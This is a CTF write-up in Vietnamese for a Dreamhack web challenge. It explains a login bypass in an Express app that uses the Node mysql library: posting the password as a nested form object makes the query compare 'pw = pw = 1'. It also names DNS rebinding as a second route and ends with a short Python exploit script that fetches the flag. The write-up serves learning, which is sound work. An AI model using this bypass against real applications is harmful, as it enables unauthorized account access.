## Recon
Nội dung của flag ở trong db
```sql
USE `cproxy`;

INSERT INTO users (_id, id, pw) VALUES (1, 'admin_inject', 'fake_pw_inject');
INSERT INTO users (_id, id, pw) VALUES (2, 'admin_watchdog', 'fake_pw_watchdog');

INSERT INTO responses (_id, uid, res) VALUES (1, 1, '{"status":200,"statusText":"OK","headers":{},"data":"DH{sample_flag_inject}","url":"flag_inject"}');
```

cũng có thể lấy flag thông qua endpoint sau: với điểu kiện requets đi từ local
```javascript
app.get('/api/local/flag', requireLocal, async (req, res) => {
    return res.send(await fs.readFile('/flag_forge', { encoding: 'ascii' }));
});
```

### Phân tích điểm yếu trong code
### hướng 1: login function

```javascript
async function doLogin(id, pw) {
    try {
        const result = await query("SELECT * FROM users WHERE id = ? AND pw = ?", [id, pw]);
        if (result.length === 1) {
            return result[0]._id;
        }
    } catch {}
}


app.post('/auth', async (req, res) => {
    const {id, pw} = req.body;
    const isRegister = 'register' in req.body;

    if (isRegister) {
        if (await db.doRegister(id, pw)) {
            return res.redirect('/auth');
        } else {
            return res.sendStatus(409);
        }
    } else {
        const uid = await db.doLogin(id, pw);
        if (uid !== undefined) {
            req.session.uid = uid;
            return res.redirect('/');
        } else {
            return res.sendStatus(401);
        }
    }
});
```
Đoạn code trên login nhưng không kiểm tra rõ kiểu dữ liệu mà user sẽ gửi lên . Trong case này phải kiếm tra `typeof==tring` thì mới chuẩn. Target sử dụng như viện `mysql` đây là thư viện dạng `Client-side SQL Formatting` nên vẫn có thể dính SQLi . 

với function login ở trên , nếu user gửi lên là một object như sau:
```json
{
    "id": "admin",
    "pw": {
        "pw": 1
    }
}
```
thì `typeof id  // string` và `typeof pw  // object` khi chạy `query()` thì thư viện `mysql` sẽ thực hiện format như sau: <br>
`id=admin` , `pw=pw=1` <br>
Chuỗi SQL thực sự gửi lên SQL server: `SELECT * FROM users WHERE id = admin AND pw =pw=1`<br>
Ở tầng SQL server khi gặp dấu `=` liên tiếp thì sẽ so sánh từ trái sang phải. Ví dụ <br>
```sql
SELECT 10 = 10 = 1;
```
so sánh 10=10 sẽ trả về `true` mà trong mysql thì trả về `1` còn là `false` thì trả về `0` . Tiếp theo thì so sánh `1=1` nên sẽ login được mà không cần biết password.

sau khi login được thì truy cập vào `api/history/1` để xem nội dung flag

### hướng 2: DNS rebinding 
ở file `net.js`
```javascript

async function get(url) {
    try {
        const aborter = new AbortController();
        setTimeout(() => aborter.abort(), 5000);

        const res = await axios.get(url, {
            maxRedirects: 0,
            signal: aborter.signal,
            validateStatus: _ => true
        });

        return (
            ({ status, statusText, headers, data }) => ({ status, statusText, headers: headers.toJSON(), data, url })
        )(res);
    } catch {
        return;
    }
}

```
gửi request theo `url` chứ không phải là `IP` đã resolver trước đó (IP được resolver để kiểm tra) 

## Khai thác
Sử dụng `Content-Type: application/x-www-form-urlencoded` để gửi object lồng nhau vì BE chỉ hỗ trợ content-type này<br>
```javascript
app.use(express.urlencoded());
```
Mã khai thác
```python
import requests

URL = 'http://host1.dreamhack.games:13256'

auth_data = {'id': 'admin_inject',
             'pw[pw]': 1
}

r = requests.Session()
r.post(URL+'/auth', data=auth_data).raise_for_status()
print(r.get(URL+'/api/history/1').json()['data'])
```